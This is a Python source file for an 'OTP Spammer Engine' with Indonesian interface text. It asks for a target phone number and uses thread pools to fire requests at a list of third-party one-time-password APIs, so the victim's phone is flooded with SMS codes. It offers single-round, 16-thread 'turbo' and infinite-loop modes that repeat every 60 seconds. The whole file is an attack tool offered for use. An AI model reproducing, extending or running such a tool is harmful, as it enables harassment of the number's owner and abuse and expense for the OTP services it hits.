#!/usr/bin/env python3
# main_engine.py - OTP Spammer Engine
# Author: GILZZ

import time
import random
import threading
import signal
import sys
from concurrent.futures import ThreadPoolExecutor, as_completed
from colorama import Fore, Style, init

from targets import TARGETS
from handlers import process_target
from utils import normalize, get_public_ip
from useragents import get_random_user_agent

init(autoreset=True)

stop_flag = False
global_callback = None

def log_target(idx, total, name, status, detail=""):
    with threading.Lock():
        if status == "SUCCESS":
            sym, col = "+", Fore.GREEN
        elif status in ["LIMITED", "BLOCKED", "RATE_LIMIT"]:
            sym, col = "!", Fore.YELLOW
        elif status in ["ERROR", "TIMEOUT", "CONN_ERR"]:
            sym, col = "x", Fore.RED
        else:
            sym, col = "-", Fore.RED
        print(f"{col}[{sym}]{Style.RESET_ALL} ({idx}/{total}) {name}: {status}" + (f" - {detail}" if detail else ""))
        
        if global_callback:
            try:
                global_callback(name, status, detail)
            except:
                pass

def run_single_round(threads=5, target=None, callback=None):
    global stop_flag, global_callback
    stop_flag = False
    global_callback = callback
    
    total_apis = len(TARGETS)
    print(f"\n{Fore.CYAN}Memulai spam menggunakan {Fore.WHITE}{total_apis}{Fore.CYAN} API{Style.RESET_ALL}\n")
    
    if target is None:
        target = input(f"{Fore.WHITE}Nomor target (08xx / +62xx): {Style.RESET_ALL}").strip()
    
    if not target:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Nomor tidak boleh kosong!")
        return False
    
    target62 = normalize(target)
    if not target62:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Format nomor tidak valid!")
        return False
    
    ip = get_public_ip()
    success_count = 0
    
    def signal_handler(sig, frame):
        global stop_flag
        stop_flag = True
        print(f"\n{Fore.YELLOW}[WARNING]{Style.RESET_ALL} Menghentikan proses...")
        raise KeyboardInterrupt
    
    original_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal_handler)
    
    try:
        with ThreadPoolExecutor(max_workers=threads) as executor:
            futures = []
            for idx, api in enumerate(TARGETS, 1):
                if stop_flag:
                    break
                futures.append(executor.submit(process_target, api, target62, ip, idx, total_apis))
            
            for future in as_completed(futures):
                if stop_flag:
                    for f in futures:
                        f.cancel()
                    break
                try:
                    if future.result():
                        success_count += 1
                except:
                    pass
    except KeyboardInterrupt:
        pass
    finally:
        signal.signal(signal.SIGINT, original_handler)
        global_callback = None
    
    print(f"\n{Fore.CYAN}[INFO]{Style.RESET_ALL} Selesai. Sukses: {success_count}/{total_apis}")
    return success_count > 0

def run_infinite_loop(target=None, callback=None):
    global stop_flag, global_callback
    stop_flag = False
    global_callback = callback
    
    total_apis = len(TARGETS)
    print(f"\n{Fore.CYAN}Memulai spam menggunakan {Fore.WHITE}{total_apis}{Fore.CYAN} API{Style.RESET_ALL}")
    print(f"{Fore.CYAN}[INFO]{Style.RESET_ALL} Infinite Loop (delay 60 detik)\n")
    
    if target is None:
        target = input(f"{Fore.WHITE}Nomor target (08xx / +62xx): {Style.RESET_ALL}").strip()
    
    if not target:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Nomor tidak boleh kosong!")
        return False
    
    target62 = normalize(target)
    if not target62:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Format nomor tidak valid!")
        return False
    
    ip = get_public_ip()
    total_success, total_fail, round_count = 0, 0, 0
    
    def signal_handler(sig, frame):
        global stop_flag
        stop_flag = True
        print(f"\n{Fore.YELLOW}[WARNING]{Style.RESET_ALL} Menghentikan proses...")
        raise KeyboardInterrupt
    
    original_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal_handler)
    
    try:
        while not stop_flag:
            round_count += 1
            print(f"{Fore.CYAN}[INFO]{Style.RESET_ALL} Round {round_count} dimulai...")
            success_count = 0
            
            with ThreadPoolExecutor(max_workers=5) as executor:
                futures = []
                for idx, api in enumerate(TARGETS, 1):
                    if stop_flag:
                        break
                    futures.append(executor.submit(process_target, api, target62, ip, idx, total_apis))
                
                for future in as_completed(futures):
                    if stop_flag:
                        for f in futures:
                            f.cancel()
                        break
                    try:
                        if future.result():
                            success_count += 1
                            total_success += 1
                        else:
                            total_fail += 1
                    except:
                        total_fail += 1
            
            if stop_flag:
                break
            
            print(f"{Fore.CYAN}[INFO]{Style.RESET_ALL} Round {round_count}: {success_count}/{total_apis} sukses")
            print(f"{Fore.CYAN}[INFO]{Style.RESET_ALL} Total: success={total_success} | fail={total_fail}")
            print(f"{Fore.CYAN}[INFO]{Style.RESET_ALL} Menunggu 60 detik...")
            
            for _ in range(60):
                if stop_flag:
                    break
                time.sleep(1)
    except KeyboardInterrupt:
        pass
    finally:
        signal.signal(signal.SIGINT, original_handler)
        global_callback = None
    
    print(f"\n{Fore.CYAN}[INFO]{Style.RESET_ALL} Total success: {total_success} | fail: {total_fail}")
    return total_success > 0

def run_turbo_mode(target=None, callback=None):
    global stop_flag, global_callback
    stop_flag = False
    global_callback = callback
    
    total_apis = len(TARGETS)
    print(f"\n{Fore.CYAN}⚡ TURBO MODE {Fore.WHITE}(16 Threads){Style.RESET_ALL}")
    print(f"{Fore.CYAN}Memulai spam menggunakan {Fore.WHITE}{total_apis}{Fore.CYAN} API{Style.RESET_ALL}\n")
    
    if target is None:
        target = input(f"{Fore.WHITE}Nomor target (08xx / +62xx): {Style.RESET_ALL}").strip()
    
    if not target:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Nomor tidak boleh kosong!")
        return False
    
    target62 = normalize(target)
    if not target62:
        print(f"{Fore.RED}[ERROR]{Style.RESET_ALL} Format nomor tidak valid!")
        return False
    
    ip = get_public_ip()
    success_count = 0
    
    def signal_handler(sig, frame):
        global stop_flag
        stop_flag = True
        print(f"\n{Fore.YELLOW}[WARNING]{Style.RESET_ALL} Menghentikan proses...")
        raise KeyboardInterrupt
    
    original_handler = signal.getsignal(signal.SIGINT)
    signal.signal(signal.SIGINT, signal_handler)
    
    try:
        with ThreadPoolExecutor(max_workers=16) as executor:
            futures = []
            for idx, api in enumerate(TARGETS, 1):
                if stop_flag:
                    break
                futures.append(executor.submit(process_target, api, target62, ip, idx, total_apis))
            
            for future in as_completed(futures):
                if stop_flag:
                    for f in futures:
                        f.cancel()
                    break
                try:
                    if future.result():
                        success_count += 1
                except:
                    pass
    except KeyboardInterrupt:
        pass
    finally:
        signal.signal(signal.SIGINT, original_handler)
        global_callback = None
    
    print(f"\n{Fore.CYAN}[INFO]{Style.RESET_ALL} Selesai. Sukses: {success_count}/{total_apis}")
    return success_count > 0